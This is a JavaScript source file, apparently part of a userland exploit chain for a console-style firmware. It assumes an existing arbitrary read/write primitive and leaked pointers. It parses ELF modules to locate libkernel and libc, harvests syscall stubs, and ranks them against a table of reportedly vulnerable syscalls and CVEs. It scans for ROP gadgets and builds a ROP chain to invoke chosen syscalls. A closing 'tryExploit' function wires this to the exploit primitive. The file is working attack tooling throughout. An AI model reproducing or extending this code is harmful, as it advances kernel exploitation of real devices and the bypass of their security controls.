/* finder.js — kernel attack-surface finder (userland only)
 *
 * Needs nothing but the arb R/W you already have. Never touches the kernel.
 *
 *   Modules  identify libkernel/libc by DT_SONAME from a heap leak
 *   Stubs    harvest every syscall stub in .text and name it from dynsym
 *   Classify match against the candidate table, present/absent
 *   Prep     build a ROP chain to actually call a stub with args
 */
"use strict";

const U64 = n => BigInt(n);
const hex = v => "0x" + BigInt(v).toString(16);

/* ── candidates ────────────────────────────────────────────────────── */
/* present = worth testing; absent = dead on this firmware */
const CANDIDATES = [
  { n: 532, id: "sys_532",     why: "OOB read, 13.60-verified", tier: 1 },
  { n: 536, id: "sys_536",     why: "negative count accepted",  tier: 1 },
  { n: 558, id: "sys_558",     why: "unchecked index",          tier: 1 },
  { n: 477, id: "mmap",        why: "chain plumbing",           tier: 0 },
  { n: 533, id: "jitshm",      why: "RWX for payload",          tier: 0 },
  { n: 539, id: "pipe2",       why: "pipe bootstrap",           tier: 0 },
  { n: 72,  id: "select",      why: "CVE-2026-45251 pair",      tier: 2 },
  { n: 209, id: "poll",        why: "CVE-2026-45251 pair",      tier: 2 },
  { n: 544, id: "pdfork",      why: "45251 reachability gate",  tier: 2 },
  { n: 59,  id: "execve",      why: "CVE-2026-7270",            tier: 1 },
  { n: 461, id: "aio_submit",  why: "kexp pipe path",           tier: 0 },
  { n: 468, id: "aio_multi",   why: "rodata anchor",            tier: 0 },
  { n: 541, id: "kqueue",      why: "45251 alt",                tier: 3 },
  { n: 20,  id: "getpid",      why: "control",                  tier: 0 }
];

const SYSCALL = [0x0f, 0x05];      // syscall
const MOV_EAX = 0xb8;
const RET = 0xc3;

/* ── Modules ───────────────────────────────────────────────────────── */
export const Modules = {
  /* read is (addr,len)->Uint8Array over our own process */
  async identify(read, cands) {
    const found = {};
    for (const c of cands) {
      let h;
      try { h = await read(c.v & ~0xfffn, 0x40); } catch (_) { continue; }
      if (dv(h, 0) !== 0x464c457fn) continue;

      const soname = await this.soname(read, c.v & ~0xfffn);
      if (!soname) continue;
      if (soname.includes("libkernel") && !found.libkernel) found.libkernel = { base: c.v & ~0xfffn, soname };
      else if (/libc/i.test(soname) && !found.libc) found.libc = { base: c.v & ~0xfffn, soname };
    }
    return found;
  },

  async soname(read, base) {
    const eh = await read(base, 0x40);
    if (dv(eh, 0) !== 0x464c457fn) return null;
    const phoff = Number(dv(eh, 0x20)), n = Number(dv(eh, 0x38)), es = Number(dv(eh, 0x36));

    let dyn = 0n, sz = 0n;
    for (let i = 0; i < n; i++) {
      const ph = await read(base + U64(phoff + i * es), 0x38);
      if (dv(ph, 0) === 2n) { dyn = dv(ph, 0x10); sz = dv(ph, 0x28); break; }
    }
    if (!dyn || sz > 0x800n) return null;

    const d = await read(dyn, Number(sz));
    let strtab = 0n, sonameOff = -1;
    for (let o = 0; o + 0x10 <= Number(sz); o += 0x10) {
      const tag = dv(d, o), val = dv(d, o + 8);
      if (tag === 5n) strtab = val;
      if (tag === 14n) sonameOff = Number(val);
    }
    if (!strtab || sonameOff < 0) return null;
    return cstr(await read(strtab + U64(sonameOff), 0x60));
  },

  /* text segment of a module */
  async text(read, base) {
    const eh = await read(base, 0x40);
    const phoff = Number(dv(eh, 0x20)), n = Number(dv(eh, 0x38)), es = Number(dv(eh, 0x36));
    for (let i = 0; i < n; i++) {
      const ph = await read(base + U64(phoff + i * es), 0x38);
      if (dv(ph, 0) !== 1n) continue;
      const fl = Number(dv(ph, 4));
      if (!(fl & 1)) continue;                       // PF_X
      const va = dv(ph, 0x10), sz = dv(ph, 0x28);
      if (sz > 0x4000000n) continue;
      return { start: va, size: sz };
    }
    return null;
  }
};

/* ── Stubs ─────────────────────────────────────────────────────────── */
export const Stubs = {
  async harvest(read, base) {
    const seg = await Modules.text(read, base);
    if (!seg) return { stubs: [], names: [] };

    const syms = await this.symbols(read, base);
    const stubs = [];

    const STEP = 0x4000;
    for (let o = 0n; o < seg.size; o += U64(STEP)) {
      const len = Number(seg.size - o < U64(STEP) ? seg.size - o : U64(STEP));
      let buf;
      try { buf = await read(seg.start + o, len); } catch (_) { continue; }

      for (let i = 0; i + 1 < buf.length; i++) {
        if (buf[i] !== SYSCALL[0] || buf[i + 1] !== SYSCALL[1]) continue;

        /* walk back for mov eax, imm32 */
        for (let b = 1; b <= 8 && i - b >= 0; b++) {
          const p = i - b;
          if (buf[p] !== MOV_EAX) continue;
          if (p + 5 > i) continue;
          if (buf[p + 3] !== 0 || buf[p + 4] !== 0) continue;   // imm < 0x10000
          const nr = buf[p + 1] | (buf[p + 2] << 8);
          if (!nr) continue;

          const at = seg.start + o + U64(p);
          stubs.push({ nr, addr: at, name: nearest(syms, at) });
          break;
        }
      }
    }

    const seen = new Set();
    return {
      stubs: stubs.filter(s => !seen.has(s.nr) && seen.add(s.nr)),
      names: syms
    };
  },

  /* dynsym as an address->name table, for labelling stubs */
  async symbols(read, base) {
    const eh = await read(base, 0x40);
    const phoff = Number(dv(eh, 0x20)), n = Number(dv(eh, 0x38)), es = Number(dv(eh, 0x36));
    let dyn = 0n, sz = 0n;
    for (let i = 0; i < n; i++) {
      const ph = await read(base + U64(phoff + i * es), 0x38);
      if (dv(ph, 0) === 2n) { dyn = dv(ph, 0x10); sz = dv(ph, 0x28); break; }
    }
    if (!dyn || sz > 0x800n) return [];

    const d = await read(dyn, Number(sz));
    let symtab = 0n, strtab = 0n, se = 0n;
    for (let o = 0; o + 0x10 <= Number(sz); o += 0x10) {
      const t = dv(d, o), v = dv(d, o + 8);
      if (t === 6n) symtab = v;
      else if (t === 5n) strtab = v;
      else if (t === 11n) se = v;
    }
    if (!symtab || !strtab || !se) return [];

    const str = await read(strtab, 0x8000);
    const out = [];
    for (let i = 1; i < 0x4000; i++) {
      const s = await read(symtab + U64(i * Number(se)), 0x18);
      const nm = Number(dv(s, 0));
      const val = dv(s, 8);
      if (!nm || !val) continue;
      const name = cstr(str.subarray(nm, nm + 0x60));
      if (name) out.push({ addr: val, name });
    }
    return out.sort((a, b) => (a.addr < b.addr ? -1 : 1));
  }
};

/* ── Classify ──────────────────────────────────────────────────────── */
export const Classify = {
  run(stubs) {
    const byNr = new Map(stubs.map(s => [s.nr, s]));
    return CANDIDATES.map(c => {
      const hit = byNr.get(c.n);
      return {
        nr: c.n, id: c.id, why: c.why, tier: c.tier,
        present: !!hit,
        addr: hit ? hit.addr : null,
        sym: hit ? hit.name : null
      };
    });
  },

  summary(rows) {
    const live = rows.filter(r => r.present);
    const t1 = live.filter(r => r.tier === 1);
    return {
      total: rows.length,
      present: live.length,
      tier1: t1.length,
      verdict: t1.length
        ? "tier-1 surface live: " + t1.map(r => r.id).join(", ")
        : "no tier-1 entry point — chain needs a different bug class"
    };
  }
};

/* ── Prep: ROP chain to invoke a stub ──────────────────────────────── */
export const Prep = {
  async gadgets(read, base) {
    const seg = await Modules.text(read, base);
    if (!seg) return null;
    const g = { pop_rdi: 0n, pop_rsi: 0n, pop_rdx: 0n, pop_rsp: 0n };

    const STEP = 0x4000;
    for (let o = 0n; o < seg.size; o += U64(STEP)) {
      const len = Number(seg.size - o < U64(STEP) ? seg.size - o : U64(STEP));
      let b;
      try { b = await read(seg.start + o, len); } catch (_) { continue; }
      for (let i = 0; i + 1 < b.length; i++) {
        if (b[i + 1] !== RET) continue;
        const a = seg.start + o + U64(i);
        if (b[i] === 0x5f && !g.pop_rdi) g.pop_rdi = a;
        else if (b[i] === 0x5e && !g.pop_rsi) g.pop_rsi = a;
        else if (b[i] === 0x5a && !g.pop_rdx) g.pop_rdx = a;
        else if (b[i] === 0x5c && !g.pop_rsp) g.pop_rsp = a;
      }
      if (g.pop_rdi && g.pop_rsi && g.pop_rdx) break;
    }
    return (g.pop_rdi && g.pop_rsi && g.pop_rdx) ? g : null;
  },

  /* chain buffer: pop rdi; a1; pop rsi; a2; pop rdx; a3; stub */
  build(g, stub, a1, a2, a3) {
    const q = [g.pop_rdi, a1, g.pop_rsi, a2, g.pop_rdx, a3, stub];
    const buf = new ArrayBuffer(q.length * 8);
    const v = new DataView(buf);
    q.forEach((x, i) => v.setBigUint64(i * 8, BigInt(x), true));
    return { bytes: new Uint8Array(buf), words: q.length };
  }
};

/* ── top-level ─────────────────────────────────────────────────────── */
export const Finder = {
  async scan(read, leaks, log) {
    const say = (m, c) => log && log(m, c);

    say("modules: identifying", "dim");
    const mods = await Modules.identify(read, leaks);
    if (!mods.libkernel) throw new Error("libkernel not found in leak set");
    say("libkernel " + mods.libkernel.soname + " @ " + hex(mods.libkernel.base), "ok");

    say("stubs: harvesting .text", "dim");
    const { stubs, names } = await Stubs.harvest(read, mods.libkernel.base);
    say("stubs: " + stubs.length + " unique, " + names.length + " symbols", "ok");

    const rows = Classify.run(stubs);
    const sum = Classify.summary(rows);

    const g = await Prep.gadgets(read, mods.libkernel.base);
    say("gadgets: " + (g ? "pivot set found" : "incomplete"), g ? "ok" : "warn");

    return {
      modules: Object.fromEntries(Object.entries(mods).map(([k, v]) => [k, { base: v.base.toString(16), soname: v.soname }])),
      stubs, rows, summary: sum, gadgets: g, names
    };
  },

  report(r) {
    return {
      at: Date.now(),
      modules: r.modules,
      verdict: r.summary.verdict,
      present: r.rows.filter(x => x.present).map(x => ({ nr: x.nr, id: x.id, sym: x.sym, addr: x.addr && x.addr.toString(16) })),
      absent: r.rows.filter(x => !x.present).map(x => x.id),
      gadgetCount: r.gadgets ? 4 : 0,
      stubTotal: r.stubs.length
    };
  }
};

/* ── helpers ───────────────────────────────────────────────────────── */
function dv(buf, o) {
  if (buf.length - o >= 8) return new DataView(buf.buffer, buf.byteOffset + o, 8).getBigUint64(0, true);
  const t = new Uint8Array(8); t.set(buf.subarray(o, o + 8));
  return new DataView(t.buffer).getBigUint64(0, true);
}
function cstr(b) {
  let n = 0; while (n < b.length && b[n]) n++;
  return new TextDecoder().decode(b.subarray(0, n));
}
function nearest(syms, at) {
  let lo = 0, hi = syms.length - 1, best = null;
  while (lo <= hi) {
    const mid = (lo + hi) >> 1;
    if (syms[mid].addr <= at) { best = syms[mid]; lo = mid + 1; }
    else hi = mid - 1;
  }
  return best && at - best.addr < 0x400n ? best.name : null;
      }
const tryExploit = async () => {
  if (!globalThis.__F) { log('finder: not loaded', 'bad'); return false; }
  const read = async (a, n) => {
    const out = new Uint8Array(n);
    for (let o = 0; o < n; o += 512) {
      const blk = RW.rd(a + BigInt(o), Math.min(512, n - o));
      out.set(new Uint8Array(blk.buffer, 0, Math.min(512, n - o)), o);
    }
    return out;
  };
  try {
    const r = await __F.scan(read, S.leak.map(e => e.v), log);
    log('finder: ' + r.summary.verdict, r.summary.tier1 ? 'ok' : 'warn');
    const blob = new Blob([JSON.stringify(__F.report(r), null, 2)], { type: 'application/json' });
    const a = document.createElement('a');
    a.href = URL.createObjectURL(blob); a.download = 'surface.json'; a.click();
    return true;
  } catch (e) { log('finder: ' + e.message, 'bad'); return false; }
};
